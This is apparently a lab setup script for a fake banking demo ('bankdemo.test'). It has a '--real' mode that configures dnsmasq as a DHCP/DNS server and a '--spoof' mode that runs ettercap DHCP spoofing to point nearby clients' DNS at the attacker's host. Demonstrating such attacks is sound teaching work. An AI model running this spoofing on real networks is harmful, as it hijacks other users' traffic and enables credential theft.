#!/usr/bin/env bash

# -e exits if a command fails, -x prints out the command calls as we run it
set -ex

# asks for root once and caches it for all sudo call later
sudo -v

if [[ -z "$1" ]]; then
    echo "Error: No argument provided."
    echo "Usage: $0 --real|--spoof"
    exit 1
fi


# Find the first network interface with a global IPv4 address.
# ip -o: output each address on one line.
# -4: only show IPv4 addresses.
# awk: select the interface name (second column), excluding "lo".
# exit: stop after finding the first matching interface.
INTERFACE=$(ip -o -4 addr show scope global | awk '$2 != "lo" {print $2; exit}')

# Get the IPv4 address assigned to the selected interface.
# awk splits the fourth column (e.g., 192.168.50.10/24) at "/".
# a[1] contains the IP address without its subnet prefix.
IP=$(ip -4 -o addr show dev "$INTERFACE" scope global | awk '{split($4,a,"/"); print a[1]; exit}')

# Display the detected network interface (e.g., enp0s3).
echo "Interface: $INTERFACE"

# Display the detected IPv4 address (e.g., 192.168.50.10).
echo "IP Address: $IP"

# Remove everything after the final "." in the IPv4 address.
# Example: 192.168.50.10 becomes 192.168.50.
# This assumes we're using a /24 subnet (255.255.255.0).
SUBNET="${IP%.*}"

# Display the first three octets of the IPv4 address.
echo "$SUBNET"


if [[ -z "$IP" ]]; then
    echo "ERROR: No IPv4 address found on $INTERFACE"
    exit 1
fi

if [[ "$1" == "--real" ]]; then
    echo "Starting real install/setup..."

    sudo apt update

    # -y for unattended installs
    sudo apt install -y dnsmasq dnsutils

    # We are using tee since it can write to files requiring root access. We want to write the config for the dnsmasq to use the interface, ip, and subnet with dns server (itself)
    sudo tee /etc/dnsmasq.d/bankdemo.conf > /dev/null <<EOF
interface=$INTERFACE
listen-address=$IP
bind-interfaces

# DNS configuration
address=/bankdemo.test/$IP

# DHCP configuration
dhcp-range=$SUBNET.100,$SUBNET.150,255.255.255.0,1h
dhcp-option=option:dns-server,$IP
EOF

    # Validate configuration
    echo "Validating dnsmasq..."
    sudo dnsmasq --test

    # Enable and restart service
    sudo systemctl enable dnsmasq
    sudo systemctl restart dnsmasq

    # check that everything is working appropriately
    sudo systemctl is-active --quiet dnsmasq || {
        echo "ERROR: dnsmasq failed to start."
        exit 1
    }

elif [[ "$1" == "--spoof" ]]; then
    echo "Running spoof install/setup..."

    sudo apt update

    # -y for unattended installs
    sudo apt install -y dnsmasq dnsutils

    # We are using tee since it can write to files requiring root access. We want to write the config for the dnsmasq to use the interface, ip, and subnet with dns server (itself)
    sudo tee /etc/dnsmasq.d/bankdemo.conf > /dev/null <<EOF
interface=$INTERFACE
listen-address=$IP
bind-interfaces

# DNS configuration
address=/bankdemo.test/$IP
EOF
    # Validate configuration
    echo "Validating dnsmasq..."
    sudo dnsmasq --test

    # Enable and restart service
    sudo systemctl enable dnsmasq
    sudo systemctl restart dnsmasq

    # check that everything is working appropriately
    sudo systemctl is-active --quiet dnsmasq || {
        echo "ERROR: dnsmasq failed to start."
        exit 1
    }

    # Only need the ettercap text interface for cli
    # tcpdump is just so we can view the dhcp traffic...
    sudo apt install -y ettercap-text-only tcpdump
    
    sudo ettercap -T -q -i $INTERFACE \
    -M "dhcp:${SUBNET}.160-170/255.255.255.0/${IP}"
else
    echo "Unknown option: $1"
fi
